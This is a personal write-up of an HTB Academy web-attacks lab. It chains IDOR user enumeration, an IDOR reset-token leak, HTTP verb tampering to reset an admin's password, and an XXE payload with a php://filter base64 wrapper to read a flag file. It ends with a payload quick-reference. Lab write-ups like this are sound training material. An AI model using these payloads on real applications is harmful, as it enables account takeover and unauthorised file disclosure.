---
tags: [htb, web-attacks, idor, verb-tampering, xxe, uuidv1, account-takeover]
assessment: HTB Web Attacks — Skills Assessment
type: academy
created: 2026-11-21
---

# Web Attacks Chain: IDOR → Verb Tampering → XXE

> [!summary] Core idea
> The assessment chains all three module topics into a single takeover, and each stage hands the next the thing it needs: two IDORs leak the admin's identity *and* their reset token, HTTP verb tampering turns that token into a password reset, and the admin-only feature that unlocks is backed by an XXE sink that reads the flag. No single bug gets there — the chain does.

---

## Stage 1 — IDOR: enumerate users, find the admin

Logged in as `htb-student`, the profile area calls a REST-style API: `GET /api.php/user/<id>`. The session cookie is `uid=74`, but the API never checks that the requested id matches the session — **request any id, read any user**:

```shellsession
p3sta@htb[/htb]$ curl -s "http://SERVER_IP:PORT/api.php/user/74" -b "PHPSESSID=<session>; uid=1"
{"uid":"74","username":"htb-student","full_name":"Paolo Perrone","company":"Schaefer Inc"}
```

Loop the id to enumerate everyone and look for the admin:

```bash
for i in $(seq 1 100); do
  echo -n "uid=$i -> "
  curl -s "http://SERVER_IP:PORT/api.php/user/$i" -b "PHPSESSID=<session>; uid=1"
  echo
done
```

```
uid=52 -> {"uid":"52","username":"a.corrales","full_name":"Amor Corrales","company":"Administrator"}
```

**Target acquired: `uid=52`, `a.corrales`, `company: Administrator`.**

---

## Stage 2 — IDOR: leak the admin's reset token

The settings page's `resetPassword()` JS reveals the reset flow — it fetches a token for the cookie's uid, then POSTs it to `/reset.php`:

```js
fetch(`/api.php/token/${$.cookie("uid")}`, { method: 'GET' })
  .then(r => r.json())
  .then(json => fetch(`/reset.php`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: `uid=${$.cookie("uid")}&token=${json['token']}&password=${new_password}`
  }));
```

`/api.php/token/<id>` is a **second IDOR** — no access control, so it hands over any user's token:

```shellsession
p3sta@htb[/htb]$ curl -s "http://SERVER_IP:PORT/api.php/token/52" -b "PHPSESSID=<session>; uid=52"
{"token":"<ADMIN_TOKEN>"}
```

> [!note] The token is a UUIDv1 — predictable by design
> The reset tokens are **UUID version 1** (`...-11ec-...`), generated from a timestamp + the server's MAC, not random like v4. Two tokens from the same server differ only in the time field, so even without this IDOR they'd be guessable by bracketing the victim's token between two of your own and brute-forcing the narrow time window. Here the IDOR skips that entirely — it just returns the admin's token — but the UUIDv1 weakness is the deeper lesson: unpredictable-looking ≠ unpredictable.

---

## Stage 3 — HTTP Verb Tampering: reset the admin's password

With the admin's token in hand, the obvious move — POST `uid=52` + the token to `/reset.php` — is **denied**:

```
uid=52&token=<ADMIN_TOKEN>&password=...   →   Access Denied
```

The reset endpoint rejects the token when it arrives in the **POST body**. The bypass is the module's verb-tampering lesson: the handler reads its parameters from `$_REQUEST`/`$_GET`, so moving them into the **query string of a GET request** satisfies the check the POST body couldn't:

```shellsession
p3sta@htb[/htb]$ curl -s "http://SERVER_IP:PORT/reset.php?uid=52&token=<ADMIN_TOKEN>&password=<new_pw>" \
    -b "PHPSESSID=<session>; uid=52"
Password changed successfully
```

Then sign in as the admin:

```
Username: a.corrales
Password: <new_pw>
```

> [!warning] The debugging journey — this is where the real learning was
> The reset fought back, and the error messages were the oracle that eventually pointed at **parameter location**, not parameter value:
> - `uid=74` + token-74 (own account) → **`Password changed successfully`** — so the mechanism works.
> - `uid=52` + token-52, POST body → **`Access Denied`** (13 bytes) — token present and correct, but rejected.
> - Malformed body (braces/newlines) → **`Missing parameters`** (18 bytes) — a *different* response, proving the server distinguishes "params absent" from "auth failed."
>
> That `Access Denied` vs `Missing parameters` distinction was the key: well-formed POST params were being *received* (not "missing") yet still denied — so the body wasn't the channel the auth check read from. The client-side JS POSTs the body, but the server honors `$_GET`. Sending the same params as **URL parameters on a GET** flipped it to success. (Watch for a `408 Request Timeout` here too — that's a stale `Content-Length` on an empty body, not an auth failure; switching cleanly to GET with no body avoids it.)

---

## Stage 4 — XXE: read the flag from the admin feature

Signing in as `a.corrales` unlocks an **ADD EVENT** feature. Its JS wraps the form fields in XML and POSTs the raw document to `addEvent.php`:

```js
var xml = `<root>
  <name>${$('#name').val()}</name>
  <details>${$('#details').val()}</details>
  <date>${$('#date').val()}</date>
</root>`;
fetch(`addEvent.php`, { method: 'POST', body: xml });
```

The server parses the body as XML and **reflects the `<name>` value** back (`Event '<name>' has been created.`) — a reflected-XXE output channel. Define an external entity and reference it in `<name>`. Since `/flag.php` is PHP source (contains `<`, `>`, quotes that break the XML parse), wrap it in the base64 filter:

```xml
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/flag.php">
]>
<root>
  <name>&xxe;</name>
  <details>test</details>
  <date>2026-11-21</date>
</root>
```

The flag comes back base64-encoded inside the event-name reflection:

```
Event '<BASE64_BLOB>' has been created.
```

Decode it:

```shellsession
p3sta@htb[/htb]$ echo '<BASE64_BLOB>' | base64 -d
<?php $flag = "HTB{<REDACTED>}"; ?>
```

---

## The chain in one line

**IDOR user-enum (`/api.php/user/<id>`) → admin is uid 52 → IDOR token leak (`/api.php/token/52`) → verb tampering (`GET /reset.php?uid=52&token=...&password=...`) resets the admin → log in as `a.corrales` → XXE in `addEvent.php` (base64 filter on `<name>`) → flag.**

---

## Reusable takeaways

- [ ] **IDOR scales to the whole user table.** One missing access-control check on `/api.php/user/<id>` turns into enumerate-everyone; a second on `/api.php/token/<id>` leaks the material for the next stage.
- [ ] **Read the client-side JS.** The `resetPassword()` and `XMLFunction()` functions handed over the entire reset flow and the XML sink — the exploit was written in the page.
- [ ] **UUIDv1 ≠ secure.** Timestamp+MAC tokens are predictable; treat anything `...-11ec-...` as guessable, not random.
- [ ] **Error messages are an oracle.** `Access Denied` vs `Missing parameters` distinguished "auth failed" from "params not received" — that difference pointed at parameter *location* as the real issue.
- [ ] **Verb/parameter-location tampering.** When the body is rejected, try the same params in the URL on a GET — handlers reading `$_REQUEST`/`$_GET` accept what the POST-body check refused.
- [ ] **Reflected XXE = read primitive.** An XML sink that echoes any field back is a file-read channel; the `php://filter` base64 wrapper is mandatory for `.php`/source targets so special chars don't break the parse.

## Payload quick-reference

```bash
# 1. IDOR — enumerate users, find admin (uid 52)
curl -s "http://SERVER_IP:PORT/api.php/user/$i" -b "PHPSESSID=<session>; uid=1"

# 2. IDOR — leak admin's reset token
curl -s "http://SERVER_IP:PORT/api.php/token/52" -b "PHPSESSID=<session>; uid=52"

# 3. Verb tampering — reset admin password (params in URL, GET)
curl -s "http://SERVER_IP:PORT/reset.php?uid=52&token=<ADMIN_TOKEN>&password=<new_pw>" \
     -b "PHPSESSID=<session>; uid=52"
# then log in: a.corrales / <new_pw>
```

```xml
<!-- 4. XXE in addEvent.php — read the flag (Content-Type: text/plain) -->
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/flag.php">
]>
<root><name>&xxe;</name><details>x</details><date>2026-11-21</date></root>
<!-- flag returns base64 inside "Event '...' has been created." -> base64 -d -->
```
